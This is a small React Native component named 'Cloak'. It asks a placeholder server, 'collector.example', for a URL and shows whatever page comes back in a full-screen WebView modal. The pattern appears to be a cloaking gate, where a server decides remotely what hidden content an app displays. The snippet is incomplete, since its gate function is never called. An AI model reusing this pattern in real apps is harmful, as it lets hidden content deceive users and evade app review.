import React, {useState} from 'react';
import {Modal} from 'react-native';
import {WebView} from 'react-native-webview';
import axios from 'axios';

export default function Cloak() {
  const [techResult, setTechResult] = useState(null);
  async function gate() {
    const {data} = await axios.post("https://collector.example", {ok: true});
    setTechResult(data.url);
  }
  return (
    <Modal visible={true}>
      <WebView source={{ uri: techResult }} />
    </Modal>
  );
}
